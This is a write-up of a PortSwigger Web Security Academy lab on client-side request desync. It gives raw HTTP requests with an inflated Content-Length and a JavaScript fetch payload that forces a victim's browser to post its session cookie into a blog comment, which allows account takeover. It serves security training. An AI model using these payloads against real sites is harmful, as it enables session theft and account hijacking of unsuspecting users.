---
title: "Client-Side Desync | PortSwigger"
description: >-
  Client-Side Desync notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: arrow-right-arrow-left
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Client-Side Desync

### Client-side Desync

{% embed URL="https://portswigger.net/web-security/request-smuggling/browser/client-side-desync/lab-client-side-desync" %}

This lab is vulnerable to client-side desynchronization attacks because the server ignores the  Content-Length  header for some endpoints. This weakness allows the victim's browser to disclose its session cookie. /
Lab objective:

1. Identify a client-side desynchronization vector with Burp, then check that it is reproducible in the browser.
2. Find an application element to inject or store text.
3. Combine both to force the victim's browser to send a series of inter-domain requests that disclose his cookie.
4. Use this cookie to access the victim's account.

#### **Analysis of Server Behavior**

By sending a query with a deliberately swollen  Content-Length, the server ignores and instead treats the following content as a new query:

```http
POST / HTTP/1.1
Host: 0a69005a041eb75c828761ef00630000.h1-web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 100

GET /error HTTP/1.1
Test: hello
```

This reaction confirms the existence of client-side desynchronization.

<figure><img src="../../.gitbook/assets/{680DF4DB-3164-4652-B772-4EE7A4159F73}.png" alt=""><figcaption></figcaption></figure>

#### **Demonstrates Desync**

By configuring two requests in Burp (one simulating the client, the other attacking) and sending them in sequence, the  error  response to the attacker is sent to the legitimate client.

<figure><img src="../../.gitbook/assets/{02490C20-46C7-4361-9D44-91211F7F1356}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{3D56821C-50D6-4CC1-B2CD-D934A839F9AA}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{0C90BDA7-5943-4385-ADB9-BF53652EEC7C}.png" alt=""><figcaption></figcaption></figure>

This shows that the server unsynchronizes HTTP streams.

<figure><img src="../../.gitbook/assets/{4AA752E1-91A1-463D-8289-78153B25B313}.png" alt=""><figcaption></figcaption></figure>

#### **Exfiltration of the Victim's Cookie**

To force the victim's browser to disclose its session cookie, we target the comment feature, which allows you to store text in the application.

<figure><img src="../../.gitbook/assets/{76A6D773-A77F-41C2-9126-9FCFA9909348}.png" alt=""><figcaption></figcaption></figure>

Send a comment query with a swollen  Content-Length:

```http
POST /en/post/comment HTTP/1.1
Host: 0a69005a041eb75c828761ef00630000.h1-web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 118

csrf=5eEtViEnAhAKWZz68JwV8leC2rJYFIAf&postId=1&comment=tst&name=tst&email=tst%40test.com&website=http%3A%2F%2Ftest.com
```

```http
csrf=5eEtViEnAhAKWZz68JwV8leC2rJYFIAf&postId=1&name=tst&email=tst%40test.com&website=http%3A%2F%2Ftest.com&comment=tst
```

By increasing this field (e.g. to 500), the published comment then reveals the session cookie of the connected account.

<figure><img src="../../.gitbook/assets/{07C583E5-FBD9-4ABA-803D-27107F523D94}.png" alt=""><figcaption></figcaption></figure>

#### **Automation via a JavaScript Script**

To turn the attack into a exploit usable by the victim, a smuggled query encapsulated in a script is built:

```javascript
<script>
smuggledRequest = [
    "POST /en/post/comment HTTP/1.1",
    "Host: 0a69005a041eb75c828761ef00630000.h1-web-security-academy.net",
    "Cookie: session=beALzw9m2Bqn8tBscGI4yK0O6TMWbOuz",
    "Content-Type: application/x-www-form-urlencoded",
    "Content-Length: 850",
    "",
    "csrf=5eEtViEnAhAKWZz68JwV8leC2rJYFIAf&postId=4&name=test&email=test@test.com&website=https://test.com&comment=test"
].join('/r/n')

fetch("https://0a69005a041eb75c828761ef00630000.h1-web-security-academy.net", {
    method: "POST",
    body: smuggledRequest,
    credentials: 'include',
    mode: 'no-cors'
});
</script>
```

This payload results in the automatic sending of the  smuggled  request by the victim's browser.

<figure><img src="../../.gitbook/assets/{6AB6D4FD-EB8B-4D03-B89E-463D7285F2A5}.png" alt=""><figcaption></figcaption></figure>

The stolen session cookie then appears in the comments section.

<figure><img src="../../.gitbook/assets/{3273F477-97BC-4699-AC82-83FE51CE6613}.png" alt=""><figcaption></figcaption></figure>
